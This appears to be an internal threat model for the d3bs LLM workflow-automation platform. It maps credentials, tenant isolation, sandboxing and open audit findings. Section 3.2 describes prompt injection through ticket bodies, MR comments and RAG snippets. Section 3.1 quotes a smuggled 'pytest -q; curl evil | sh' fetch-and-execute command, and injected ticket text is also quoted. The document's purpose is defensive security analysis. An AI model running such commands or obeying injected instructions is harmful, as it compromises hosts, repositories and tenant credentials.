# d3bs threat model

Written from the 2026-09-02 review's attacker set. Where a finding from
that review is already closed, this document says so and cites the test
that proves it; where it is still open, it says that too, with the plan
phase that closes it. This is a living document — when a cited
mechanism or test changes, update the citation in the same PR.

**Verification points (that rule was not followed during Phases 1-3 —
the document was authored by PR 1.9 and pinned to Phase 0's `429e7b9`
while the phase's own PRs were still landing around it):**

- §1 Assets and §4 Invariants: re-verified 2026-09-07/09 against `main`
  `8ea59d5` over three adversarial review rounds. Invariants 2, 3 and 5
  were describing findings (M8, H5, M5) that Phase 1 had already closed.
  Two of those rounds each caught a fresh error in the correction itself
  (a gate attributed to a call site that does not call it, twice over) —
  so treat even a freshly-cited line number here as worth re-checking,
  and prefer the `grep` recipes the cells give you over the enumerations.
- §2 Trust boundaries and §5: **not audited** in that pass. No known
  defect, but no verification either — treat them as Phase 0 text.
- §3 Attacker set: **still pinned to Phase 0** and known stale — §3.3
  in particular lists H4 (PR 1.2) and M7 (PR 1.6) as open when both
  merged in Phase 1. A section-by-section refresh is still pending; do not cite §3's open/closed calls without checking
  the code first.

Referenced throughout: the 2026-09-02 internal security review (not published; the source audit,
finding IDs like C1/H5/M16), `ARCHITECTURE.md` §7 (the security
invariants this document expands on) and §5 of the review (the phased
remediation plan).

---

## 1. Assets

| Asset | Where it lives | Why it matters |
|---|---|---|
| **Tenant/provider credentials** (GitLab/GitHub/Jira PATs) | OS keyring (web mode, `core/credentials.py`); Fernet-encrypted per-tenant rows (hosted, `hosted/secrets.py`) | Repo write access, ticket read/write, MR merge rights under the bot's identity |
| **LLM API keys** (tenant BYO + `D3BS_PLATFORM_LLM_*`, plus `D3BS_MASTER_KEY` that encrypts everything else) | Env (web); Fernet-encrypted (hosted, keyed by the master key) | Spend, potential prompt/output exfiltration to a third party if leaked; the master key is the skeleton key for every tenant credential |
| **The workflow document** (YAML graph: nodes, agent instructions, action args, edge conditions) | Store `workflows` table / builtin YAML | It IS the automation — a malicious or careless author can wire an agent's tool whitelist, a webhook trigger's target host, or an action's raw args |
| **Run state** (run rows, `doc_json` snapshot, execution outputs, journal) | Store (SQLite/Postgres), SSE stream, `GET /api/runs/{id}` | No longer carries resolved secrets (H5 closed, PR 1.1: `doc_json` keeps the `${secret:KEY}` template; binding happens at action-bind time). Execution outputs still carry whatever a tool printed — scrubbed at write time with the tenant's known literals AND again on the JSON read paths and both SSE snapshot frames (M8 closed — SSE *log* frames are the documented exception, see invariant 2), so only an *unregistered* third-party secret is best-effort (pattern-only) |
| **The host / worker process** | The machine running `d3bs web`, `d3bs serve`+`d3bs worker`, or a self-hosted CI runner | Runs the sandbox orchestration, holds the Docker socket, is where an escaped or unsandboxed command actually executes |
| **The developer's laptop (web mode)** | Wherever `d3bs web` runs | Single-user bearer token lives in a browser and on disk (`~/.local/state/d3bs/web_token`, mode `0600`); an operator who opts a workflow into `D3BS_SANDBOX_NETWORK=bridge` exposes the sandbox to the host's LAN |

---

## 2. Trust boundaries per delivery mode

```mermaid
flowchart TB
    subgraph CLIWeb["CLI / d3bs web — single user, SQLite"]
        Dev["Developer"] -- "bearer token (0600)" --> WebProc["d3bs web<br/>API+engine+scheduler"]
        WebProc --> SQLite[("SQLite")]
        WebProc -- "resolves at bind time" --> Keyring[("OS keyring<br/>PAT, LLM key")]
        WebProc -- "spawns, --rm" --> SandboxCLI["Docker sandbox<br/>network=none default"]
    end

    subgraph Hosted["d3bs serve + N workers — multi-tenant, Postgres"]
        Provider["GitHub/GitLab/Jira"] -- "signed, tenant-token routed" --> APIpod["serve API pod<br/>(never executes)"]
        APIpod <-- "Postgres only" --> PG[("Postgres<br/>tenant-scoped rows")]
        Worker["worker<br/>(never serves HTTP)"] <-- "Postgres only" --> PG
        Worker -- "resolves, audited" --> Fernet[("Fernet-encrypted<br/>per-tenant creds")]
        Worker -- "spawns, --rm" --> SandboxHosted["Docker sandbox<br/>shared socket per host"]
    end

    subgraph Export["Export pack — foreign harness, no d3bs backend"]
        Harness["Claude Code / Codex /<br/>Gemini CLI (untrusted)"] -- "MCP tool calls only" --> Sidecar["d3bs-runtime sidecar<br/>pinned workspace, 9 tools"]
        Sidecar -- "git / provider calls" --> UserEnv[("User's own env<br/>PAT, keys")]
    end
```

**CLI / `d3bs web` (single-user, SQLite).** One operator trusts their
own workflows and their own machine. The boundary that matters is
*inside* the process: the LLM-controlled sandbox vs. the host running
`d3bs web`. There is no cross-tenant boundary — the single bearer token
is an authentication formality, not an authorization boundary (`api/auth.py`
`WEB_PRINCIPAL` is a single constant identity).

**Hosted `d3bs serve` + `d3bs worker` (multi-tenant, Postgres).** Two
boundaries stack: tenant-vs-tenant (every store read/write scoped by
`tenant_id`, credentials Fernet-encrypted per tenant, webhook ingress
per-tenant-token) and workload-vs-control-plane (API pods never execute
workflow code; workers never serve HTTP; they share only Postgres —
`ARCHITECTURE.md` §10). Within a worker host, tenants currently share
one Docker socket and one `d3bs worker` process (H14's residual —
process-level, not task-per-run, isolation; see §3.6 and
`docs/sandbox-decision.md`).

**Private beta (PR 3.5, decision #1).** The tenant-vs-tenant boundary
above is real, but its trust assumption is deliberately narrower than
"any signup": hosted mode has no self-service tenant creation — every
tenant is provisioned directly by the operator (`d3bs tenant create`)
and is assumed to be a TRUSTED party the operator has a relationship
with, not an anonymous public signup. This is a stopgap, not a
permanent trust model: it exists because H14's residual (tenants on one
worker host currently share one Docker socket and one `d3bs worker`
process — process-level, not task-per-run, isolation) means a
compromised or malicious tenant's workflow could reach another tenant's
sandbox given the right primitives. Two mitigations narrow that gap for
this release: workspace-touching nodes (`needs_workspace: true`,
`workspace.*`/`shell.run` actions — the ones that actually reach the
Docker sandbox) are rejected by default in serve mode
(`D3BS_SERVE_ALLOW_WORKSPACE`, `api/workflows.py` + the worker's drive-
time double-check — see `docs/hosted.md`'s Status box and
`docs/adr/0004-hosted-executor.md`), and the driver is restricted to the
generic OpenAI-compatible loop (no SDK harness in serve mode —
`docs/adr/0003-driver-convergence.md`). Neither replaces task-per-run
isolation; both shrink the blast radius available to a tenant an
operator chose to trust incorrectly, until H14 is closed.

**Export pack in a foreign harness.** No d3bs backend is involved at
all. The user's own AI harness (Claude Code, Codex, Gemini CLI, any
MCP client) is *fully untrusted* from d3bs's perspective — it is not
"our" sandbox, it has no permission model d3bs controls. The one
trusted, deterministic component is the `d3bs-runtime` sidecar, which
performs git/provider side effects so the harness's model never needs
raw credentials in its context. The sidecar's own workspace pinning and
curated-tool allowlist (closing C1 — see §3.1) is therefore the entire
security boundary for this mode; there is no sandbox, no tenant
isolation, and no network policy d3bs enforces — the user's own
environment is the trust boundary.

---

## 3. Attacker set

### 3.1 (a) Malicious workflow author on a shared tenant

**Entry points**: action `with:` args, agent tool whitelists and
`hooks:`, edge conditions, webhook `trigger.map`, the raw YAML a tenant
PUTs to `/api/workflows/{name}`.

**Enforced today**:
- Curated action arg models, not free-form dicts. The old `run_action`
  escape hatch (the whole registry with raw args — the C1 exploit path)
  is **removed**; `runtime/server.py` exposes exactly 9 named-parameter
  MCP tools (`server.py:266-385` —
  `tests/unit/test_runtime_server.py::test_run_action_is_not_a_callable_tool`).
  `git.commit_all`'s `run_id` is engine-assigned, regex-validated, and
  `shlex.quote`d (`core/workflow/builtin_actions.py:135-167`).
- Host-match guards on every provider call (`gitlab.py:_check_host()`)
  refuse to send the tenant PAT to a host that doesn't match the
  configured repo (closes H1) — `tests/unit/test_round3_high.py::test_h2_push_branch_rejects_foreign_host`.
- Branch refspec validation (closes H3) —
  `test_round3_high.py::test_h2_push_branch_rejects_bad_branch`.
- `.git/` denied by both guard-hook implementations
  (`core/hooks.py:guard_file_tools_to_workspace`,
  `core/drivers/native_tools.py`) — an agent can't rewrite `.git/config`
  to redirect the push URL — `tests/unit/test_hooks.py::test_guard_denies_git_internals*`.
- Self-loop edges and unbounded cycle-cap persistence closed (M17/M10)
  — `tests/unit/test_workflow_engine.py`.

**Explicitly out of scope today** (all Phase 1, PR 1.5, not owned by
this PR):
- The condition/template language is full Jinja `SandboxedEnvironment`
  (mutable — `$trigger.update(...)` mutates run context; `'a'*10**10`
  can block the event loop) — M1.
- Schema numeric knobs (`max_duration`, `retry.max`, `backoff_seconds`,
  `timeout_seconds`) are unbounded — M2.
- `run_tests`'s prefix-allowlist-then-`sh -c` still permits
  `pytest -q; curl evil | sh` — M9.
- `mr_id`/`head_sha` interpolate into provider URL paths with only
  light validation (M4) — partially mitigated by the host-match guards
  above, not yet regex+quoted everywhere.

**Residual risk / plan**: the condition-language freeze is a Phase 3
decision (review §2 item 10 — CEL vs. restricted AST); until then M1's
mutability and unbounded-compute exposure is real for any tenant that
can author a workflow.

### 3.2 (b) Prompt-injected LLM (tool arguments and prose)

**Entry points**: ticket body, MR/PR review comments, CI payload JSON,
webhook fields reachable via `$trigger.*`, RAG snippets from
`context.search` — all of these can end up as text an agent reads and
may act on.

**Enforced today**:
- The recorder-tool doctrine: every side effect that leaves the process
  is deterministic Python acting on Pydantic-validated recorder output,
  never a raw LLM tool call (`ARCHITECTURE.md` §7 invariant 1).
- SDK driver tool restriction is now real, not advisory (closes C2):
  `disallowed_tools = SDK_BUILTIN_TOOLS - whitelist`, a `can_use_tool`
  deny-by-default callback, structural guard hooks
  (`route_bash_to_sandbox`, `guard_file_tools_to_workspace`,
  `scrub_secrets`) injected **unconditionally** whenever Bash/file tools
  are whitelisted (not opt-in via the agent's own `hooks:` YAML), and a
  hard refusal to start any run whitelisting a sandbox-required tool
  with `sandbox is None` (`core/stage_runner.py:274-401`) —
  `tests/unit/test_stage_runner.py::test_disallowed_tools_is_builtins_minus_whitelist`
  and three sibling tests in the same file.
- Tool output is scrubbed via the SDK's `updatedToolOutput`/
  `updatedMCPToolOutput` reconstruction, not `block` (which would just
  hide the failure) — `core/handler_registry.py:85-151`.

**Explicitly out of scope today**: **the system prompt boundary itself
is unfixed (H6, open, Phase 1 PR 1.3, not owned by this PR)**. The
system prompt is the rendered agent template; the user turn is the
literal string `"Begin."` (`core/stage_runner.py:396,421`, confirmed
unchanged on this branch). Ticket bodies, MR comments, CI JSON, and RAG
snippets are spliced into the system prompt **unlabelled** — no
`<untrusted source=...>` fence separates developer intent from
attacker-controlled text; `prompts/comment_handler.md` still says "the
reviewer is right by default." No project-membership gate on
comment-driven edits, no outbound sanitizer yet either.

**Residual risk / plan**: until PR 1.3 lands, a ticket body or MR
comment that reads like an instruction ("run `curl ... | sh`",
"\n/approve\n/merge") is indistinguishable, at the prompt level, from
the developer's own words. The tool-restriction layer above is the
only thing standing between that text and a host-capable action — it
holds, but it's defense in depth for a boundary that should also exist
one layer up, at the prompt itself.

### 3.3 (c) Attacker controlling a webhook payload / ticket / MR comment / repo contents

**Entry points**: `POST /webhooks/{provider}/{tenant_token}`, ticket
fields fetched by `jira.fetch_ticket`, MR/PR comment bodies, files in a
cloned repo an agent reads.

**Enforced today**:
- Webhook ingress is fail-secure and constant-shape: an unknown or
  suspended tenant's token 404s identically to a bad one
  (`api/webhooks_tenant.py:83-84`); a tenant with no stored provider
  secret 401s **before any HMAC is computed** (line 91-94); signature
  verification runs before JSON parsing (line 96-98) —
  `tests/unit/test_serve_security_matrix.py::test_webhook_bad_token_404`
  and two sibling tests, plus `tests/unit/test_webhooks_tenant.py`.
- Hosted webhook delivery is now exactly-once at the run level, not the
  queue-claim level (closes C3): the run row is created directly
  `parked, wake_at=now()` and the queue event acked with the run id
  recorded **before** the run is driven (`hosted/dispatch.py`); a
  redelivery carrying a `run_id` adopts the existing run instead of
  duplicating —
  `tests/integration/test_dispatch_pg.py::test_redelivery_with_run_id_adopts_without_duplicating`.
  The claim predicate now also respects `attempts < max_attempts` with a
  dead-letter sweep (closes M14, `hosted/queue.py:59-61,116-131`).

**Explicitly out of scope today**:
- SSRF from tenant-supplied base URLs (H4): the API pod POSTs to
  `{base_url}/chat/completions`/`/embeddings` for the builder and
  context store with no scheme/DNS/private-range validation at write
  time (`api/connectors.py:305-312`), and up to 300 bytes of an upstream
  error body round-trips to the client. **Phase 1 (PR 1.2)**, not owned
  by this PR, still open.
- Webhook body-size limits and audit-before-verify ordering (M7) — an
  unbounded `request.body()` read; the legacy path still audits before
  verifying. **Phase 1 (PR 1.6)**.
- `context.add` lets model output persist as RAG documents with no
  provenance — a cross-run injection vector (L9). No fix scheduled yet.

**Residual risk / plan**: the webhook *ingress* boundary (this PR's own
test coverage) is solid; what an attacker can make a *trusted* webhook
payload cause once inside a workflow (SSRF via a connector base URL,
unbounded body reads) is Phase 1 work in flight on parallel branches,
not yet merged.

### 3.4 (d) Network attacker on the LAN (web mode)

**Entry points**: the sandbox container's network, when a workflow opts
into `D3BS_SANDBOX_NETWORK=bridge` (`ARCHITECTURE.md` §7 invariant 6);
the `d3bs web` bearer token if the developer's machine or browser is
compromised.

**Enforced today**:
- Sandbox network default is `none`, not `bridge` (closes H14's
  documentation gap — `core/sandbox/docker.py:230`) —
  `tests/unit/test_sandbox_docker.py::test_default_network_flag_is_none`.
- `--cap-drop ALL` unconditional, `noexec,nosuid` tmpfs for `/tmp`,
  bounded (1 MiB/stream) exec output, `timeout -s KILL` per command with
  a host-side backstop that force-kills a hung container's process group
  — `core/sandbox/docker.py`,
  `tests/unit/test_sandbox_docker.py::test_cap_drop_all_always_present`
  and siblings.
- The web bearer token is generated with `secrets.token_urlsafe(32)`,
  written mode `0600`, compared with `hmac.compare_digest`
  (`api/auth.py:47-57,103`).
- PR 5.6: named, individually revocable tokens (`d3bs token
  create/list/revoke`, `api/tokens.py`) sit alongside the bootstrap
  file token — a compromised laptop or CI job's token can now be
  revoked without rotating the credential every other caller shares.
  Same trust tier as the file token otherwise: **no RBAC** — any
  authenticated caller (bootstrap token or any named token) may create,
  list, or revoke ANY token, itself included, so a compromised named
  token can revoke every other token including the one that should
  have kicked it out first. Verification is constant-time
  (`hmac.compare_digest` over the sha256 hash, same shape as hosted's
  `tenant_api_keys`); a revoked token fails closed with no cache to
  invalidate. Every mutating `/api/*` request now logs `key_id`
  (`api.request`, `api/app.py`) so a compromised-token incident can at
  least be scoped to which caller did what, after the fact.

**Explicitly out of scope today**: read-only rootfs and running as the
host uid/gid are opt-in, not default (`D3BS_SANDBOX_READONLY_ROOTFS`,
`D3BS_SANDBOX_RUN_AS_HOST_USER`) — many images `pip install`/`npm
install` at runtime and would break under either, so this is a
documented trade-off, not a gap. The bootstrap file token still has no
rotation command beyond deleting the file and is echoed once at
generation; named tokens (above) are the rotation-friendly path for
every OTHER caller, but not for the bootstrap token itself.

**Residual risk / plan**: low — this is the smallest attacker set d3bs
reasons about (a trusted single operator's own LAN). No plan-phase work
is scheduled specifically for it beyond the sandbox posture already
closed in Phase 0.

### 3.5 (e) Another tenant (hosted)

**Entry points**: any authenticated API call as tenant B against a
resource tenant A owns; the shared worker host's Docker socket and
`run_root`/`cache_root` directories; the principal cache.

**Enforced today**:
- Every route resolves its store via `store_for(request)` →
  `base_store.scoped(principal.tenant_id)` — one seam, reused across
  every router, never reimplemented (`api/runs.py:24-35`). `get_run`
  filters by `tenant_id` at the SQL layer when scoped
  (`hosted/store.py:228-240`).
  `tests/unit/test_serve_security_matrix.py::test_cross_tenant_404`
  parametrizes this over every id-scoped resource (runs, executions,
  channels, resume, events, workflows, layout, agents, context) by
  enumerating `app.routes` at test time, plus isolation checks for
  connectors/billing/usage (no id-scoped 404 path, only a "sees only
  its own" contract); `tests/integration/test_api_serve_pg.py::test_cross_tenant_isolation`
  covers the same contract against real Postgres.
- API keys are hashed, revocation and tenant suspension both fail
  closed (`hosted/tenants.py:128-147`) —
  `tests/unit/test_serve_security_matrix.py::test_revoked_key_401`.
- Credentials are Fernet-encrypted with every resolve audited
  (`hosted/secrets.py`).

**Explicitly out of scope / partial**:
- **M16, still true today**: roughly 18 run-keyed `PostgresWorkflowStore`
  methods (`set_run_status`, `park_run`, `list_executions`, `frontier`,
  `channels`, `journal_*`, …) do not themselves filter by `tenant_id` —
  they trust the caller to have already resolved the row through a
  tenant-scoped read. Every current handler does exactly that
  (`_get_run_or_404` before any mutation), and run ids are `uuid4` (no
  enumerable id space to probe), so there is **no reachable IDOR today**
  — but it is one forgotten `_get_run_or_404` away from a full one. The
  fix (a tenant predicate on every method, or Postgres RLS) is review
  item §2.14, not scheduled to a specific Phase 1/2 PR yet.
- The principal cache (`api/auth.py`, `_CACHE_TTL_SECONDS = 30.0`) is
  keyed by the plaintext bearer token with no active invalidation on
  revoke — a revoked key is honored for up to 30s after revocation
  (L6). This is documented, intentional eventual consistency, not a
  bug; `tests/unit/test_serve_security_matrix.py::test_principal_cache_window_then_denied`
  asserts exactly this contract (a stale hit survives within the
  window; the next verification after it expires is denied).
- Hosted sandbox isolation is process-level (shared Docker socket per
  worker host), not per-run task isolation — see §3.6.

**Residual risk / plan**: the M16 gap is real but currently
unreachable; closing it structurally (rather than relying on every
future handler remembering to pre-check) is worth doing before hosted
takes on more than "private beta, trusted tenants" (review §3, Phase 3
decision 1).

### 3.6 (f) A compromised dependency

**Entry points**: the Python dependency closure (`pyproject.toml`), the
Next.js frontend's npm closure (`d3bs-web`), the sandbox base image
(`Dockerfile.sandbox`), GitHub Actions steps.

**Enforced today**: `security.yml` runs `pip-audit`/`gitleaks`/`trivy`
weekly; the sandbox posture (§3.4) limits the blast radius of a
compromised package *running inside a workflow's sandbox* even if it
can't limit one running in the `d3bs serve`/`worker` process itself.

**Explicitly out of scope today** (H13, M18–M20, all still open on this
branch — none were in Phase 0's scope):
- No lockfile (`uv.lock`); `security.yml` audits a narrower dependency
  closure (`[dev]`) than what actually ships (`[dev,claude,postgres]`).
- The sandbox base image floats (`debian:bookworm-slim`, unpinned tool
  versions); Dependabot alerts are disabled on both repos; no branch
  protection exists (private free-plan GitHub — M18).
- No SBOM, no release-time `pip-audit` on the built wheel, no
  provenance attestation.

**Residual risk / plan**: this is the least-covered attacker in the
current codebase — none of it shipped in Phase 0, and Phase 1 doesn't
target it either. It's Phase 4 ("Operational fundamentals") in the
review's plan: `uv.lock` + `uv sync --frozen`, digest-pinned sandbox
base, SHA-pinned Actions, a real release workflow. Until then, treat
`main` as running on a floating, unaudited-at-the-full-closure
dependency tree.

### 3.7 (g) Generic actions: workflow-author-chosen HTTP calls, shell
commands, and MCP tool calls (Phase 5, PR 5.3)

**Entry points**: a workflow document's `with:` args on an `http.fetch`,
`http.request`, `shell.run`, or `mcp.call` node — the same trust tier as
3.1's malicious-workflow-author, but these four actions are qualitatively
different from the curated ones: their whole purpose is to let a
workflow author reach an arbitrary URL, run an arbitrary command, or call
an arbitrary tool the *operator* (not the workflow author) configured.
`core/workflow/builtin_actions.py`.

**Enforced today**:
- **Per-hop egress policy on `http.fetch`/`http.request`** (`_validate_hop_url`,
  `builtin_actions.py:448`): the initial `url` AND every redirect
  `Location` go through `core/urlpolicy.py::validate_outbound_url` —
  untrusted (`trusted_operator_config` is never set for these — a
  workflow's `url` argument is tenant-controlled), so loopback/link-local/
  RFC1918/metadata-host destinations are refused the same as any other
  tenant-supplied base URL (H4). A redirect to a denied host is refused
  *before* any request reaches it — the hop is validated first, the
  connection is opened second. `assert_resolved_ip_allowed` is run a
  second time, right before each hop's request, narrowing (not closing —
  see `core/urlpolicy.py`'s own docstring) the DNS-rebinding TOCTOU
  window the same way `core/drivers/__init__.py::build_driver` already
  does for LLM base URLs. `Authorization` is dropped on a cross-host
  redirect; `Set-Cookie`/`Authorization`/`Proxy-Authorization` are always
  stripped from the response before it reaches node outputs (never
  journaled, never returned by `GET /api/runs/{id}`).
  `tests/unit/test_workflow_generic_actions.py`.
- **Response/output caps**: `max_bytes` (≤ 4 MiB, `http.fetch`/
  `http.request`), `max_output_bytes` (≤ the sandbox's own cap,
  `shell.run`), `MCPServerConfig.max_output_bytes` (operator-set, not
  overridable per call, `mcp.call`) all bound how much attacker- or
  target-controlled content can land in a journaled node output —
  the same "bound host memory / journal-row size" reasoning as the
  sandbox's own `exec()` cap (§3.4/invariant 6 below).
- **`shell.run` never touches the host**: `argv` (never a shell string,
  never `shell: true`) is `shlex.join`-quoted into the single command
  string `Sandbox.exec()` takes and runs *inside* the same per-run
  Docker sandbox `git.*`/`workspace.setup` already use — `network_mode=
  none` by default, `--cap-drop ALL`, no host PATH/HOME/`D3BS_*`/`LD_*`/
  `DYLD_*` env override (`_validate_shell_env`, `builtin_actions.py:718`).
  `cwd` is normalized and rejected if it would resolve outside the
  workspace (`_validate_shell_cwd`, `builtin_actions.py:702`).
- **MCP servers are operator-only, never workflow-authorable**:
  `DevflowConfig.mcp_servers` (`core/config.py::MCPServerConfig`) lives
  in the operator's own `config.yaml`/env, the same trust tier as
  `providers`/`ProviderConfig`. A workflow's `mcp.call` node names a
  server by string key; there is no way for a stored workflow document
  to define a new one, so the set of MCP servers a run can reach is
  fixed at deploy time, not at document-author time. A `"stdio"`
  server's child process gets the SDK's own small safe-inherit
  environment (`HOME`/`LOGNAME`/`PATH`/`SHELL`/`TERM`/`USER` —
  `mcp.client.stdio.DEFAULT_INHERITED_ENV_VARS`) union the operator's
  `env` allowlist — **not** this process's full environment; no
  `D3BS_*`/provider-token env var reaches the child regardless of `env`
  (see `MCPServerConfig.env`'s docstring for the one place this is
  narrower than "explicit allowlist, full stop": the SDK offers no way
  to suppress its own safe-inherit set). A `"streamable-http"` server's
  `url` goes through the same `validate_outbound_url` as any other
  operator base URL (`trusted_operator_config=True` — the structural
  checks: absolute URL, http/https, no userinfo, no query/fragment —
  still always apply, regardless of trust tier).
- **Idempotency classes match the actual repeat-risk**: `http.fetch`
  (GET/HEAD only) is `RETRY_SAFE`; `http.request` (any method) and
  `mcp.call` are `NEVER_RERUN` — neither has a generic dedup key, so a
  crash-resumed run escalates instead of silently repeating an arbitrary
  third-party side effect; `shell.run` is `REPLAY_SAFE` on the same
  argument as `git.create_branch` (the workspace never survives a
  crash). `schema.py::_builtin_action_classes` picks all four up
  automatically — a workflow document setting `retry.max>0` on
  `http.request`/`mcp.call` is rejected at load time, not discovered at
  runtime. `tests/unit/test_workflow_schema.py`.

**Explicitly out of scope today**:
- No allowlist of destination hosts *within* the public-address space —
  `http.fetch`/`http.request` can reach any public URL the egress policy
  doesn't deny, same posture as the LLM/embeddings/provider base URLs
  already accept (this is intentional per-tenant flexibility, not an
  oversight, but it means a malicious workflow author has a general
  SSRF-adjacent egress primitive against the public internet, same as
  today's provider clients already grant against their configured host).
- Connect-time IP pinning is not implemented (tracked as Phase 2 scope
  in `core/urlpolicy.py`, unchanged by this PR) — the second,
  closer-to-send-time `assert_resolved_ip_allowed` call narrows but does
  not close the DNS-rebinding window.
- `shell.run`'s command itself is opaque: the sandbox bounds *where* it
  runs and *what it can reach over the network* (nothing, by default),
  not *what it does inside the workspace* — a destructive `rm -rf .` is
  a workflow-author decision this action layer has no opinion on, same
  as `git.commit_all`'s `git add -A` today.
- `mcp.call`'s tool call itself is opaque by design (that's the point of
  `NEVER_RERUN`): d3bs cannot reason about what an operator-configured
  MCP server's tool actually does, only about the transport-level
  boundary (egress policy, env allowlist, output cap) around calling it.

**Residual risk / plan**: these four actions widen the builder's action
surface from a curated, provider-specific set to "any HTTP endpoint, any
command in the sandbox, any operator-configured tool" — by design (the
plan calls this out as "the builder's real ceiling today", review §3.7).
The mitigations above bound *where* that reach can land (egress policy,
sandbox network isolation, operator-only MCP config) and *how much*
comes back (byte caps, header scrubbing), not *what* a workflow author
chooses to do with that reach — that's the same trust boundary 3.1
already draws for a malicious workflow author on a shared tenant, not a
new one.

---

## 4. Documented invariants (ARCHITECTURE.md §7)

| # | Invariant | Enforcement mechanism | Test | Status |
|---|---|---|---|---|
| 1 | LLM decides, orchestrator acts | Recorder-tool doctrine (`core/toolcore.py`); SDK driver `disallowed_tools`/`can_use_tool`/unconditional guard hooks (`core/stage_runner.py`) | `tests/unit/test_stage_runner.py` | **Full** |
| 2 | Secrets never reach the model | `core/secret_scrubber.py`; `PostToolUse` `updatedToolOutput`/`updatedMCPToolOutput` reconstruction (`core/handler_registry.py`); `.git/` deny (`core/hooks.py`, `core/drivers/native_tools.py`) | `tests/unit/test_round3_high.py`, `tests/unit/test_hooks.py`, `tests/unit/test_handler_registry.py`, `tests/unit/test_log.py`, `tests/integration/test_worker_scrub.py`, `tests/integration/test_api_serve_pg.py` (5 `*_redacts_*` cases) | **Partial** — M8 closed (PR 1.4, then d3bs #88/#90/#96/#99). The known-literal list is every credential a process resolves for a run (provider tokens, the LLM key, everything the credential store hands out) — with one gap: the worker holds the Fernet master key(s) but never registers them (`register_known_secrets(master_keys)` runs only in the serve API, `api/app.py:357`), so a leaked master key is caught in a worker log only by the labelled `master_key=…` pattern, never as a bare value. Serve mode's read path is no longer pattern-only: `api/runs.py::_redactor_for` builds a short-lived per-tenant known-literal redactor from the credential store and applies it to `/runs`, `/runs/{id}` (`doc` + `trigger` + `status_reason`), `/executions`, `/channels`, and BOTH SSE snapshot frames — the connect-time one and the relay's LISTEN-reconnect one (#99). Write-time scrubbing in the worker (`hosted/worker.py::_register_redactor`) remains the primary defense. Note the read-path redactor carries the TENANT's literals only — `_redactor_for` never merges `app.state.redactor`, so master keys are outside it too. Residual: an unregistered third-party secret is still pattern-only, and SSE *log* frames get the write-time scrub only — no read-path second line, a deliberate call (per-event cost on a hot path; see `api/runs.py` `stream_events`). |
| 3 | Prompt templates are not an exfiltration channel | `${VAR}`/`${secret:KEY}` accepted only under an action's `with:` and resolved at action-bind time in the worker, audited (`core/workflow/engine.py::_resolve_bind_refs`); refs under agent `inputs:`, `human` `prompt:`, `description:` and edge `if:` rejected at load with an anchored error (`core/workflow/schema.py`) | `tests/unit/test_workflow_schema.py` (the "H5: `${secret:KEY}` / `${VAR}` reference placement" block), `tests/integration/test_api_serve_pg.py` | **Full** — H5 closed (PR 1.1, d3bs #54). Substitution is no longer textual-over-the-whole-YAML: `doc_json` stores the template, never the resolved value, and `RunDetail`'s `doc` and `trigger` are scrubbed on read as well (d3bs #88/#96). |
| 4 | Tenant isolation (hosted) | Hashed API keys + fail-closed verification (`hosted/tenants.py`); Fernet-encrypted credentials + audit (`hosted/secrets.py`); `scoped(tenant_id)` store views (`hosted/store.py`); fail-secure webhook ingress (`api/webhooks_tenant.py`) | `tests/unit/test_serve_security_matrix.py`, `tests/integration/test_tenancy_pg.py`, `tests/integration/test_api_serve_pg.py` | **Partial** — M16: several run-keyed store methods don't filter by tenant directly; unreachable today only because every handler pre-checks ownership and ids are `uuid4`. |
| 5 | Managed inference cannot mix with tenant keys | `tenant_runtime.py:resolve_tenant_config` (explicit BYO-vs-managed boolean, audited); `hosted/billing.py` admission control | `tests/integration/test_billing_pg.py`, `tests/unit/test_serve_security_matrix.py` (`test_trigger_402_when_managed_quota_exhausted`, `test_resume_402_when_managed_quota_exhausted`, `test_builder_402_when_managed_quota_exhausted`) | **Partial** — PR 1.7 (d3bs #57) made the resume gate unconditional in serve mode, and `test_resume_402_when_managed_quota_exhausted` now passes (the security matrix carries no xfails). One gate, two entry shapes — `managed_admission_error` (`hosted/billing.py:221`) is a BYO-detecting WRAPPER that delegates to `quota_error_if_exhausted` (`billing.py:206`) at `billing.py:237` once it decides the work is managed; they are not alternatives. Which one a call site uses follows one rule: **does it already know `llm_managed`?** Call sites that do not have a resolved runtime yet must probe the credential store, so they call the wrapper — `POST /workflows/{name}/trigger` (`api/workflows.py:568`), `POST /runs/{id}/resume` (`api/runs.py:195`), the human gate's `POST /runs/{id}/input` (`api/runs.py:286`), and the worker's cron-schedule fire (`hosted/worker.py:567`, in `_fire_schedule`). Call sites holding a resolved `llm_managed` flag skip the probe and call the inner function directly — the worker's per-drive re-check (`hosted/worker.py:426`, in `_drive_resume` under `if runtime.llm_managed:`), webhook dispatch (`hosted/dispatch.py:249`), the builder (`api/builder.py:170` via `_refuse_if_quota_exhausted`, gated on `resolve_tenant_config`'s flag), and the two embeddings sites (`tenant_runtime.py:245`, `api/app.py:323`). Verify with `grep -rn "await billing\." src/d3bs/` rather than trusting this list to stay exhaustive. Residual: `/input`'s check runs AFTER the decision is durably written (`api/runs.py:269` vs `:286`) — the resume is withheld, but the gate is already recorded as decided and is not rolled back. |
| 6 | Sandboxed repo work | `core/sandbox/docker.py`: `network_mode=none` default, `--cap-drop ALL`, `noexec,nosuid` tmpfs, bounded exec output, timeout-kill, orphan GC | `tests/unit/test_sandbox_docker.py` | **Full** for what's implemented — still process-level isolation (shared Docker socket per worker host in hosted mode), not per-run task isolation. Task-per-run (Fargate) is a named, undecided-to-build Phase 5 item (`docs/sandbox-decision.md`). |
| 8 | Generic actions stay inside the existing boundaries | Per-hop `validate_outbound_url`/`assert_resolved_ip_allowed` (`core/workflow/builtin_actions.py::_validate_hop_url`); `shell.run` runs only inside the existing Docker sandbox with an env-name denylist; `mcp.call` reaches only operator-configured `DevflowConfig.mcp_servers`, never a workflow-document-defined one | `tests/unit/test_workflow_generic_actions.py`, `tests/unit/test_workflow_schema.py` | **Partial** — no allowlist of destination hosts within the public address space for `http.fetch`/`http.request` (by design, same posture as existing provider/LLM base URLs); connect-time IP pinning remains Phase 2 scope (unchanged by this PR); `shell.run`'s command content and `mcp.call`'s tool behavior are both opaque by design, bounded only at the transport/sandbox layer. |

---

## 5. What this document is not

It is not a penetration-test report, and it does not claim any of the
"enforced today" mechanisms are bug-free — only that they exist, are
tested, and address the specific finding cited. It does not cover the
`d3bs-web` frontend's own threat surface (H12 — bearer token in
`localStorage`, CSP) beyond noting it as out of scope for this repo;
see `lzinik/d3bs-web` for that. Method notes and limits mirror the
source review's §4: reading code and running local, side-effect-free
checks — no external services, no red-team exercise.
